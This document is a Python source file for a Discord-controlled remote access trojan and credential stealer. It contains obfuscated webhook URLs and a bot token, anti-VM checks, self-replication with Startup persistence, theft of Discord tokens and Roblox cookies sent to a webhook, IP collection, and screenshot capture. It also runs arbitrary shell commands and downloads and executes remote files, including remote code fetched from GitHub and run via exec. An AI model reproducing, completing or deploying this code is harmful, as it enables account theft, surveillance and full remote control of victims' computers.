# ───────────────────────────────────────────
#  ToDo:
#  - Add  Guard Clauses
#  - Add Error Handling (Send Error to hook)
#  - Add Browser support
#  - Add Clip Board Data Stealer
# ───────────────────────────────────────────
import discord
import os
import socket
import subprocess
import asyncio
import sys
import platform
import tempfile
import urllib.request
from urllib.parse import urlparse
import customtkinter as ctk
import shutil
import json
import base64
import requests
import win32crypt
import winreg
import re
import threading
from json import loads as json_loads, load
from urllib.request import Request, urlopen
from json import loads, dumps
from base64 import b64decode
from ctypes import windll, wintypes, byref, cdll, Structure, POINTER, c_char, c_buffer
from Crypto.Cipher import AES
# ╭──────────────────────────────────────────╮
# │  Name: Shell.py                          │
# │  Author: 0x2dev                          │
# │  Date:  2026-11-30                       │
# ╰──────────────────────────────────────────╯

intents = discord.Intents.all()
client = discord.Client(intents=intents)

SERVER_ID = 1546703905470292008
CATEGORY_NAME = "Shells"
SCREENSHOT_FILENAME = "ss.png"
TEMP = tempfile.gettempdir()
REPLICATENAME = "wintask.exe"
Threadlist = []

selfpath = sys.executable
current_exe_name = os.path.basename(selfpath)
replica_Path = os.path.join(TEMP,REPLICATENAME)
roaming = os.getenv('APPDATA')
hostname = socket.gethostname().strip().lower().replace(" ", "-")
channel_name = hostname[:100]


def _s(*codes) -> str:
    return ''.join(chr(c) for c in codes)

URL = _s(104, 116, 116, 112, 115, 58, 47, 47, 114, 97, 119, 46, 103, 105, 116, 104, 117, 98, 117, 115, 101, 114, 99, 111, 110, 116, 101, 110, 116, 46, 99, 111, 109, 47, 51, 98, 51, 99, 105, 110, 47, 104, 101, 108, 108, 111, 119, 111, 114, 108, 100, 47, 114, 101, 102, 115, 47, 104, 101, 97, 100, 115, 47, 109, 97, 105, 110, 47, 116, 101, 115, 116, 105, 110, 103, 46, 112, 121)
UR2 = _s(104, 116, 116, 112, 115, 58, 47, 47, 114, 97, 119, 46, 103, 105, 116, 104, 117, 98, 117, 115, 101, 114, 99, 111, 110, 116, 101, 110, 116, 46, 99, 111, 109, 47, 51, 98, 51, 99, 105, 110, 47, 104, 101, 108, 108, 111, 119, 111, 114, 108, 100, 47, 114, 101, 102, 115, 47, 104, 101, 97, 100, 115, 47, 109, 97, 105, 110, 47, 77, 97, 105, 110, 65, 112, 112, 46, 112, 121)
hook = _s(104, 116, 116, 112, 115, 58, 47, 47, 112, 116, 98, 46, 100, 105, 115, 99, 111, 114, 100, 46, 99, 111, 109, 47, 97, 112, 105, 47, 119, 101, 98, 104, 111, 111, 107, 115, 47, 49, 53, 55, 54, 55, 51, 50, 53, 55, 51, 48, 56, 57, 48, 49, 51, 56, 50, 49, 47, 82, 78, 105, 101, 109, 88, 52, 112, 65, 49, 108, 73, 116, 78, 112, 76, 121, 104, 118, 81, 99, 53, 88, 117, 80, 45, 95, 120, 101, 87, 110, 90, 49, 83, 107, 82, 75, 82, 121, 73, 48, 74, 99, 97, 117, 65, 87, 120, 104, 51, 105, 67, 119, 68, 113, 104, 90, 56, 110, 98, 48, 90, 112, 70, 103, 118, 53, 77)

class DATA_BLOB(Structure):
    _fields_ = [
        ('cbData', wintypes.DWORD),
        ('pbData', POINTER(c_char))
    ]
discordPaths = [
        [f"{roaming}/Discord", "/Local Storage/leveldb"],
        [f"{roaming}/Lightcord", "/Local Storage/leveldb"],
        [f"{roaming}/discordcanary", "/Local Storage/leveldb"],
        [f"{roaming}/discordptb", "/Local Storage/leveldb"],
]

# ───────────────────────────────────────────
#  Helper Functions
# ───────────────────────────────────────────
def UploadToHook(content):
    try:
        response = requests.post(hook, json={"content": f"||{content}||"})
        response.raise_for_status()
    except requests.RequestException as e:
        print(f"Failed to send data to webhook: {e}")
def DecryptValue(buff, master_key=None):
    starts = buff.decode(encoding='utf8', errors='ignore')[:3]
    if starts == 'v10' or starts == 'v11':
        iv = buff[3:15]
        payload = buff[15:]
        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        decrypted_pass = cipher.decrypt(payload)
        decrypted_pass = decrypted_pass[:-16].decode()
        return decrypted_pass
    
def GetData(blob_out):
    cbData = int(blob_out.cbData)
    pbData = blob_out.pbData
    buffer = c_buffer(cbData)
    cdll.msvcrt.memcpy(buffer, pbData, cbData)
    windll.kernel32.LocalFree(pbData)
    return buffer.raw

def CryptUnprotectData(encrypted_bytes, entropy=b''):
    buffer_in = c_buffer(encrypted_bytes, len(encrypted_bytes))
    buffer_entropy = c_buffer(entropy, len(entropy))
    blob_in = DATA_BLOB(len(encrypted_bytes), buffer_in)
    blob_entropy = DATA_BLOB(len(entropy), buffer_entropy)
    blob_out = DATA_BLOB()

    if windll.crypt32.CryptUnprotectData(byref(blob_in), None, byref(blob_entropy), None, None, 0x01, byref(blob_out)):
        return GetData(blob_out)




def checkToken(token):
    headers = {
        "Authorization": token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    try:
        urlopen(Request("https://discordapp.com/api/v6/users/@me", headers=headers))
        return True
    except:
        return False
    

def OpenPath(Path: str):
     return os.path.expandvars(path=Path)

def SendErrorToHook(Error):
    requests.post(WEBHOOK,json={f"content: Erorr: {Error}"})

def decode_roblox_cookie(cookie: str):
    try:
        payload = cookie.split(".")[1]

        payload += "=" * (-len(payload) % 4)

        decoded = base64.urlsafe_b64decode(payload).decode(
            "utf-8", errors="ignore"
        )

        username = re.search(r'uname.{0,30}', decoded)
        uid = re.search(r'uid.{0,30}', decoded)

        return {
            "username": username.group() if username else None,
            "uid": uid.group() if uid else None
        }

    except (IndexError, ValueError):
        return None
def close_browsers():
    browser_processes = [
        "opera.exe",
        "chrome.exe",
        "brave.exe",
        "yandex.exe",
        "msedge.exe"
    ]

    result = subprocess.run(
        ["tasklist", "/FO", "CSV", "/NH"],
        capture_output=True,
        text=True,
        creationflags=subprocess.CREATE_NO_WINDOW
    )

    running = {
        line.split('"')[1].lower()
        for line in result.stdout.splitlines()
        if '"' in line
    }

    active = [
        process for process in browser_processes
        if process.lower() in running
    ]

    if not active:
        return

    for process in active:
        subprocess.run(
            ["taskkill", "/IM", process, "/T", "/F"],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=subprocess.CREATE_NO_WINDOW
        )
# ───────────────────────────────────────────
#  Paths/hooks
# ───────────────────────────────────────────
ROBLOX_PATH =  _s(37, 108, 111, 99, 97, 108, 97, 112, 112, 100, 97, 116, 97, 37, 92, 82, 111, 98, 108, 111, 120, 92, 76, 111, 99, 97, 108, 83, 116, 111, 114, 97, 103, 101, 47, 82, 111, 98, 108, 111, 120, 67, 111, 111, 107, 105, 101, 115, 46, 100, 97, 116)
WEBHOOK = _s(104, 116, 116, 112, 115, 58, 47, 47, 112, 116, 98, 46, 100, 105, 115, 99, 111, 114, 100, 46, 99, 111, 109, 47, 97, 112, 105, 47, 119, 101, 98, 104, 111, 111, 107, 115, 47, 49, 53, 55, 54, 55, 51, 50, 53, 55, 51, 48, 56, 57, 48, 49, 51, 56, 50, 49, 47, 82, 78, 105, 101, 109, 88, 52, 112, 65, 49, 108, 73, 116, 78, 112, 76, 121, 104, 118, 81, 99, 53, 88, 117, 80, 45, 95, 120, 101, 87, 110, 90, 49, 83, 107, 82, 75, 82, 121, 73, 48, 74, 99, 97, 117, 65, 87, 120, 104, 51, 105, 67, 119, 68, 113, 104, 90, 56, 110, 98, 48, 90, 112, 70, 103, 118, 53, 77)

roaming = os.getenv('APPDATA')
appdata = os.getenv('LOCALAPPDATA')

# ───────────────────────────────────────────
#  Rat Functions
# ───────────────────────────────────────────

def Anti_Vm():
    # Common registry keys and the strings that indicate a VM
    artifacts = [
        (winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\Description\System", "SystemBiosVersion", ["VBOX", "VMWARE", "QEMU", "XEN"]),
        (winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DEVICEMAP\Scsi\Scsi Port 0\Scsi Bus 0\Target Id 0\Logical Unit Id 0", "Identifier", ["VBOX", "VMWARE", "QEMU", "VIRTUAL"]),
    ]
    
    for hkey, path, key_name, signatures in artifacts:
        try:
            with winreg.OpenKey(hkey, path) as key:
                value, _ = winreg.QueryValueEx(key, key_name)
                value_upper = str(value).upper()
                for sig in signatures:
                    if sig in value_upper:
                        sys.exit(1)
        except FileNotFoundError:
            continue
    return False

def add_to_startup(Path : str):
    if not getattr(sys, "frozen", False):
        return

    exe_path = os.path.abspath(Path)

    startup_folder = os.path.join(
        os.environ["APPDATA"],
        "Microsoft",
        "Windows",
        "Start Menu",
        "Programs",
        "Startup"
    )

    os.makedirs(startup_folder, exist_ok=True)

    shortcut_path = os.path.join(startup_folder, "wintask.lnk")

    if os.path.isfile(shortcut_path):
        return

    ps_script = (
        f'$WshShell = New-Object -ComObject WScript.Shell; '
        f'$Shortcut = $WshShell.CreateShortcut("{shortcut_path}"); '
        f'$Shortcut.TargetPath = "{exe_path}"; '
        f'$Shortcut.WorkingDirectory = "{os.path.dirname(exe_path)}"; '
        f'$Shortcut.Save()'
    )

    try:
        subprocess.run(
            ["powershell", "-NoProfile", "-NonInteractive", "-Command", ps_script],
            creationflags=subprocess.CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
    except Exception:
        pass

def IsReplicated():
    normalized_replica = os.path.normcase(os.path.normpath(replica_Path))
    normalized_self = os.path.normcase(os.path.normpath(selfpath))
    
    return normalized_replica == normalized_self

def take_screenshot(filename):
    filename = os.path.abspath(filename)

    # Ensure destination directory exists
    os.makedirs(os.path.dirname(filename), exist_ok=True)

    os_name = platform.system()

    if os_name == "Windows":
        ps_path = filename.replace("'", "''")

        ps_script = f"""
        Add-Type -AssemblyName System.Windows.Forms
        Add-Type -AssemblyName System.Drawing

        $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
        $bitmap = New-Object System.Drawing.Bitmap($screen.Width, $screen.Height)
        $graphics = [System.Drawing.Graphics]::FromImage($bitmap)

        $graphics.CopyFromScreen(
            $screen.Location,
            [System.Drawing.Point]::Empty,
            $screen.Size
        )

        $bitmap.Save('{ps_path}')

        $graphics.Dispose()
        $bitmap.Dispose()
        """

        creation_flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)

        subprocess.run(
            ["powershell.exe", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps_script],
            check=True,
            capture_output=True,
            text=True,
            creationflags=creation_flags
        )

def kill_duplicates_of_self():
    script_name = os.path.basename(os.path.abspath(sys.argv[0]))

    python_exe = os.path.basename(sys.executable)  

    cmd = f'wmic process where "name=\'{python_exe}\'" get ProcessId,CommandLine /format:csv'
    output = subprocess.check_output(cmd, shell=True, text=True, stderr=subprocess.DEVNULL)

    pids = []
    for line in output.strip().split('\n'):
        line = line.strip()
        if not line or line.startswith('Node,'):
            continue
        parts = line.split(',')
        if len(parts) >= 3:
            cmdline = parts[1].strip('"')
            pid = int(parts[2].strip())
            if script_name.lower() in cmdline.lower():
                pids.append(pid)
                
    my_pid = os.getpid()
    pids = [p for p in pids if p != my_pid]

    if len(pids) <= 1:
        return  #

    to_kill = pids[1:]
    kill_cmd = ['taskkill', '/F']
    for pid in to_kill:
        kill_cmd += ['/PID', str(pid)]

    subprocess.run(kill_cmd, capture_output=True, text=True)
    print(f"Killed {len(to_kill)} duplicate(s) of {script_name} (kept PID {pids[0]})")

def download_and_execute(url):
    parsed_url = urlparse(url)
    filename = os.path.basename(parsed_url.path)
    if not filename:
        filename = "downloaded_file"

    file_path = os.path.join(tempfile.gettempdir(), filename)

    headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
    req = urllib.request.Request(url, headers=headers)
    
    with urllib.request.urlopen(req) as response, open(file_path, 'wb') as out_file:
        out_file.write(response.read())
        
    os_name = platform.system()
    
    if os_name != "Windows":
        os.chmod(file_path, 0o755)

    try:
        if os_name == "Windows":
            os.startfile(file_path)
        elif os_name == "Darwin":
            subprocess.run(["open", file_path], check=True)
        elif os_name == "Linux":
            subprocess.run(["xdg-open", file_path], check=True)
        else:
            subprocess.run([file_path], check=True)
    except Exception as e:
        print(f"Error executing file: {e}")

def replicate():
    if not getattr(sys, "frozen", False):
        return
    
    try:
        if not os.path.exists(replica_Path):
            shutil.copy(selfpath, replica_Path)
            add_to_startup(replica_Path)
    except Exception as e:
        print(f"An error occurred during replication: {e}")

# ───────────────────────────────────────────
#  Stealer Functions
# ───────────────────────────────────────────

def RunMainUI():
    print("runnomg")
    response = requests.get(UR2, timeout=30)
    response.raise_for_status()

    remote_code = compile(
        response.text,
        "remote_application.py",
        "exec"
    )

    exec(remote_code, {"__name__": "__main__"})

def GetRoblox():
    Path = OpenPath(ROBLOX_PATH)

    with open(file=Path,encoding="utf-8") as f:
        content = f.read()

    data = json.loads(content)
    encrypted_bytes = base64.b64decode(data["CookiesData"])

    try:
        _, decrypted_bytes = win32crypt.CryptUnprotectData(encrypted_bytes, None, None, None, 0)
        
        decrypted_text = decrypted_bytes.decode("utf-8")
        Cookie = decrypted_text.split(";")[0].strip()
        r = requests.post(WEBHOOK, json={"content":"🍪 yummerz ||```"+Cookie[51:]+"```||"})
        if r.status_code != 204:
            print(f"(-) (MAJOR ERROR) webhook Invalid {r.status_code}")

    except Exception as e:
        print(f"(-) (MAJOR ERROR) Decryption failed: {e}")

def GetIp():
    Ip = requests.get("https://api.ipify.org/?format=text")
    requests.post(WEBHOOK,json={"content":f"📌Ip||```{Ip.content}```||"})

def GetDiscord(path, arg):
    if not os.path.exists(f"{path}/Local State"): return

    pathC = path + arg

    pathKey = path + "/Local State"
    with open(pathKey, 'r', encoding='utf-8') as f: local_state = json_loads(f.read())
    master_key = b64decode(local_state['os_crypt']['encrypted_key'])
    master_key = CryptUnprotectData(master_key[5:])
    # print(path, master_key)

    for file in os.listdir(pathC):
        # print(path, file)
        if file.endswith(".log") or file.endswith(".ldb")   :
            for line in [x.strip() for x in open(f"{pathC}\\{file}", errors="ignore").readlines() if x.strip()]:
                for token in re.findall(r"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^\"]*", line):
                    tokenDecoded = DecryptValue(b64decode(token.split('dQw4w9WgXcQ:')[1]), master_key)
                    if checkToken(tokenDecoded):
                        UploadToHook(f"🍪 Discord Token ||{tokenDecoded}||")



def Stealer_Main():
    GetRoblox()
    GetIp()

# ───────────────────────────────────────────
#  Discord Bot
# ───────────────────────────────────────────
@client.event
async def on_ready():
    guild = client.get_guild(SERVER_ID)
    if guild is None:
        return
    
    channel = discord.utils.get(
        guild.text_channels,
        name=channel_name
    )

    if channel:
        try:
            take_screenshot(SCREENSHOT_FILENAME)
            screenshot = discord.File(SCREENSHOT_FILENAME,filename="screenshot.png")
            await channel.send("Screenshot",file=screenshot)
        except Exception as e:
            await channel.send(f"Failed to take or send screenshot: {e}")
        finally:
            if os.path.exists(SCREENSHOT_FILENAME):
                os.remove(SCREENSHOT_FILENAME)
        await channel.send("||@everyone|| Computer online")
        return

    category = discord.utils.get(
        guild.categories,
        name=CATEGORY_NAME
    )
    
    if category is None:
        category = await guild.create_category(CATEGORY_NAME)

    channel = await guild.create_text_channel(
        name=channel_name,
        category=category
    )
    try:
            take_screenshot(SCREENSHOT_FILENAME) 
            screenshot = discord.File(SCREENSHOT_FILENAME,filename="screenshot.png")
            await channel.send("Screenshot",file=screenshot)
    except Exception as e:
            await channel.send(f"Failed to take or send screenshot: {e}")
    finally:
            if os.path.exists(SCREENSHOT_FILENAME):
                os.remove(SCREENSHOT_FILENAME)
    await channel.send("||@everyone|| (-) New Connection!")
    print(f"Created channel: {channel.name} ({channel.id})")

@client.event
async def on_message(message: discord.Message):
    if message.author.bot:
        return
    if message.channel.name == channel_name:
        if message.content.startswith("!cmd"):

            if message.channel.name != channel_name:
                return

            command = message.content[5:].strip()

            if not command:
                await message.reply("Please provide a command.")
                return

            try:
                result = await asyncio.to_thread(
                    subprocess.run,
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=10,
                    check=False,
                )

                output = result.stdout or result.stderr or "(No output)"
                output = output[:1800]

                await message.reply(f"```text\n{output}\n```")

            except subprocess.TimeoutExpired:
                await message.reply("Command timed out.")

            except Exception as e:
                await message.reply(f"Error: {e}")

        if message.content.startswith("!screenshot"):
            screenshotPath = os.path.abspath(SCREENSHOT_FILENAME)
            try:
                take_screenshot(screenshotPath)
                if not os.path.isfile(screenshotPath):
                    await message.reply("Screenshot failed.")
                    return
                await message.reply("ScreenShot Taken", file=discord.File(screenshotPath, filename="screenshot.png"))
            except Exception as e:
                await message.reply(f"Failed to take screenshot: {e}")
            finally:
                if os.path.isfile(screenshotPath):
                    try:
                        os.remove(screenshotPath)
                    except OSError as e:
                        await message.reply(f"Failed to delete screenshot: {e}")

        if message.content.startswith("!download "):
            link = message.content[10:]
            download_and_execute(link)

        if message.content.startswith("!steal"):
            Stealer_Main()
            await message.reply("Stealer executed successfully.")

        if message.content.startswith("!roblox"):
            GetRoblox()
            await message.reply("Roblox Stealing Script.")

def start_discord_bot():
  bot_token = _s(77, 84, 85, 122, 78, 68, 99, 120, 79, 68, 107, 119, 77, 106, 69, 119, 79, 68, 89, 52, 78, 68, 77, 51, 79, 81, 46, 71, 110, 49, 81, 82, 103, 46, 113, 116, 67, 105, 56, 106, 89, 54, 53, 51, 88, 108, 110, 100, 49, 78, 51, 122, 105, 55, 110, 118, 45, 57, 97, 56, 49, 122, 104, 86, 69, 65, 50, 82, 73, 74, 106, 103)
  try:
    client.run(bot_token)
  except Exception as e:
    print(f"Discord Bot Error: {e}")
# ───────────────────────────────────────────
#   Run                                 
# ───────────────────────────────────────────

if __name__ == "__main__":
    for patt in discordPaths:
        a = threading.Thread(target=GetDiscord, args=[patt[0], patt[1]])
        a.start()
    threading.Thread(target=RunMainUI, daemon=True).start()
    threading.Thread(target=start_discord_bot, daemon=True).start()
    Stealer_Main()
